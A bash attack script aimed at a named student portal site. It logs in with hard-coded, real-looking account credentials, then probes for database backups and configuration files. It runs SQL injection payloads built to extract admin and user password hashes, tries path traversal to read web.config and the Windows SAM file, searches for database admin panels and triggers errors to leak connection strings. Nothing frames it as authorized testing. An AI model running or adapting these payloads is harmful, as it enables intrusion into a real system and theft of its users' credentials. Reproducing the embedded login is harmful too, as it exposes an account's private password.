#!/bin/bash
# Database Access & Password Extraction Attack

BASE_URL="https://portal.cloudcampus24.com"
COOKIE_FILE="/tmp/db_attack_cookies.txt"

GREEN='\033[0;32m'
YELLOW='\033[1;33m'
RED='\033[0;31m'
CYAN='\033[0;36m'
NC='\033[0m'

echo "================================================================================"
printf "${CYAN}Database Access & Password Extraction Attack${NC}\n"
echo "================================================================================"
echo ""

# Re-login
csrf=$(curl -s -k --cookie-jar "$COOKIE_FILE" "${BASE_URL}/UserAuth/Login" | \
    grep -o '__RequestVerificationToken.*value="[^"]*"' | grep -o 'value="[^"]*"' | cut -d'"' -f2)
curl -s -k -L -X POST -H "Content-Type: application/x-www-form-urlencoded" \
    -d "UserName=DHA570292@dcc&Password=Byazid129&__RequestVerificationToken=${csrf}" \
    --cookie-jar "$COOKIE_FILE" --cookie "$COOKIE_FILE" \
    "${BASE_URL}/UserAuth/Login" > /dev/null

printf "${GREEN}[+] Authenticated session established${NC}\n\n"

# PHASE 1: Search for exposed database files and backups
printf "${YELLOW}[PHASE 1] Searching for Database Backups & Exposed Files${NC}\n"
echo "================================================================================"
echo ""

db_files=(
    # SQL Server backups
    "/backup/database.bak"
    "/backup/db.bak"
    "/backup/cloudcampus.bak"
    "/backups/database.bak"
    "/db/backup.bak"
    "/App_Data/database.bak"
    "/App_Data/backup.bak"
    
    # Database files
    "/App_Data/database.mdf"
    "/App_Data/database.ldf"
    "/App_Data/cloudcampus.mdf"
    "/database.mdf"
    
    # SQL scripts
    "/backup/users.sql"
    "/backup/database.sql"
    "/db/users.sql"
    "/sql/users.sql"
    "/scripts/database.sql"
    
    # Configuration files with connection strings
    "/web.config"
    "/Web.config"
    "/web.config.bak"
    "/web.config.old"
    "/appsettings.json"
    "/appsettings.production.json"
    "/appsettings.development.json"
    "/connectionstrings.config"
    "/database.config"
    
    # Common backup locations
    "/.git/config"
    "/.env"
    "/.env.production"
    "/config.php"
    "/configuration.php"
    
    # Error logs that might contain connection strings
    "/logs/error.log"
    "/logs/application.log"
    "/App_Data/Logs/error.log"
    "/elmah.axd"
)

printf "${YELLOW}[*] Testing ${#db_files[@]} potential database file locations...${NC}\n\n"

for file in "${db_files[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${file}")
    status=$(echo "$response" | tail -1)
    content=$(echo "$response" | head -n -1)
    
    if [ "$status" = "200" ]; then
        # Check if it's actual content, not an error page
        if ! echo "$content" | grep -qi "not found\|404\|error"; then
            printf "${GREEN}[!!!] FOUND: ${file} (${status})${NC}\n"
            echo "$content" > "/tmp/db_file_$(echo $file | tr '/' '_').txt"
            
            # Check for connection strings or passwords
            if echo "$content" | grep -Eqi "password|connectionstring|server=|database="; then
                printf "${CYAN}[!] Contains connection string or passwords!${NC}\n"
                echo "$content" | grep -Ei "password|connectionstring|server=" | head -5 | sed 's/^/    /'
            fi
            echo ""
        fi
    fi
done

# PHASE 2: SQL Injection for Data Extraction
printf "\n${YELLOW}[PHASE 2] Advanced SQL Injection for Database Access${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Testing SQL injection in authenticated endpoints${NC}\n\n"

# SQL injection payloads to extract user data
sqli_payloads=(
    # UNION-based to extract users
    "' UNION SELECT UserName,PasswordHash,Email,NULL,NULL FROM AspNetUsers--"
    "' UNION SELECT UserName,PasswordHash,'',1,2 FROM AspNetUsers WHERE UserName LIKE '%admin%'--"
    "' UNION SELECT table_name,column_name,'',1,2 FROM information_schema.columns--"
    
    # Error-based SQL injection
    "' AND 1=CONVERT(int,(SELECT TOP 1 UserName FROM AspNetUsers))--"
    "' AND 1=CONVERT(int,(SELECT TOP 1 PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc'))--"
    
    # Boolean-based blind
    "' AND (SELECT COUNT(*) FROM AspNetUsers WHERE UserName='Admin@dcc')>0--"
    "' AND ASCII(SUBSTRING((SELECT PasswordHash FROM AspNetUsers WHERE UserName='Admin@dcc'),1,1))>64--"
    
    # Time-based blind
    "'; WAITFOR DELAY '00:00:05'--"
    "' AND IF(1=1,BENCHMARK(5000000,MD5('test')),0)--"
)

# Test SQL injection in profile/student endpoints
test_endpoints=(
    "/Student/StudentProfile/GetStudent?id="
    "/UserProfile/ProfileFull?id="
    "/Student/StudentProfile?id="
    "/api/user?id="
)

for endpoint in "${test_endpoints[@]}"; do
    printf "${YELLOW}[*] Testing SQL injection in: ${endpoint}${NC}\n"
    
    for payload in "${sqli_payloads[@]:0:5}"; do  # Test first 5 payloads
        encoded_payload=$(echo "$payload" | jq -sRr @uri)
        
        response=$(curl -s -k --cookie "$COOKIE_FILE" \
            --max-time 10 \
            "${BASE_URL}${endpoint}${encoded_payload}")
        
        # Check for SQL errors that leak information
        if echo "$response" | grep -Eqi "sql|syntax|database|column|table|AspNetUsers"; then
            printf "${GREEN}[!!!] POSSIBLE SQL INJECTION!${NC}\n"
            printf "${CYAN}    Endpoint: ${endpoint}${NC}\n"
            printf "${CYAN}    Payload: ${payload:0:60}...${NC}\n"
            echo "$response" | grep -Ei "sql|error|exception" | head -10 | sed 's/^/    /'
            echo "$response" > "/tmp/sqli_result_$(date +%s).html"
            echo ""
        fi
        
        # Check for data extraction
        if echo "$response" | grep -Eqi "admin@dcc|passwordhash|0x[0-9a-f]{10,}"; then
            printf "${GREEN}[!!!] DATA EXTRACTION SUCCESSFUL!${NC}\n"
            echo "$response" | head -50
            echo ""
        fi
    done
done

# PHASE 3: Test for LFI/Path Traversal to access database files
printf "\n${YELLOW}[PHASE 3] Local File Inclusion / Path Traversal${NC}\n"
echo "================================================================================"
echo ""

lfi_payloads=(
    "../../../web.config"
    "..\\..\\..\\web.config"
    "....//....//....//web.config"
    "../../../../../windows/system32/config/sam"
    "../../App_Data/database.mdf"
    "../../../App_Data/Logs/error.log"
)

lfi_params=(
    "?file="
    "?path="
    "?document="
    "?page="
    "?template="
)

printf "${YELLOW}[*] Testing LFI/Path Traversal...${NC}\n\n"

for param in "${lfi_params[@]}"; do
    for payload in "${lfi_payloads[@]}"; do
        response=$(curl -s -k --cookie "$COOKIE_FILE" \
            "${BASE_URL}/Report/AccademicTranscript/Index${param}${payload}")
        
        if echo "$response" | grep -Eqi "connectionstring|password=|server=|database="; then
            printf "${GREEN}[!!!] LFI SUCCESSFUL! File read: ${payload}${NC}\n"
            echo "$response" | head -30
            echo ""
        fi
    done
done

# PHASE 4: Search for SQL Management interfaces
printf "\n${YELLOW}[PHASE 4] Searching for Database Management Interfaces${NC}\n"
echo "================================================================================"
echo ""

db_interfaces=(
    "/phpmyadmin"
    "/phpMyAdmin"
    "/pma"
    "/mysql"
    "/mssql"
    "/sqlmanager"
    "/dbadmin"
    "/database"
    "/adminer.php"
    "/adminer"
)

for interface in "${db_interfaces[@]}"; do
    response=$(curl -s -k -w "\n%{http_code}" --cookie "$COOKIE_FILE" "${BASE_URL}${interface}")
    status=$(echo "$response" | tail -1)
    
    if [ "$status" = "200" ]; then
        content=$(echo "$response" | head -n -1)
        if echo "$content" | grep -Eqi "login|database|mysql|sql server|adminer"; then
            printf "${GREEN}[+] Found database interface: ${interface}${NC}\n"
        fi
    fi
done

# PHASE 5: Error-based information disclosure
printf "\n${YELLOW}[PHASE 5] Triggering SQL Errors for Information Disclosure${NC}\n"
echo "================================================================================"
echo ""

printf "${YELLOW}[*] Sending malformed requests to trigger SQL errors...${NC}\n\n"

error_triggers=(
    "/UserProfile/ProfileFull?id=';SELECT%20*%20FROM%20users--"
    "/Student/StudentProfile?id='%20OR%201=1--"
    "/UserProfile/ProfileFull?id=CONVERT(int,'test')"
    "/Student/StudentProfile/GetStudent?id=999999999'"
)

for trigger in "${error_triggers[@]}"; do
    response=$(curl -s -k --cookie "$COOKIE_FILE" "${BASE_URL}${trigger}")
    
    if echo "$response" | grep -Eqi "sql|database|exception|stack trace|connection"; then
        printf "${GREEN}[+] SQL error triggered!${NC}\n"
        echo "$response" | grep -Eio "(sql|exception|error|stack)[^<]*" | head -10 | sed 's/^/    /'
        
        # Check for connection string in error
        if echo "$response" | grep -Eqi "data source|server=|password="; then
            printf "${CYAN}[!!!] CONNECTION STRING LEAKED!${NC}\n"
            echo "$response" | grep -Eo "(Data Source|Server|Password|Database)=[^;\"]*" | sed 's/^/    /'
        fi
        echo ""
    fi
done

echo ""
echo "================================================================================"
printf "${CYAN}Database Attack Phase Complete${NC}\n"
echo "================================================================================"
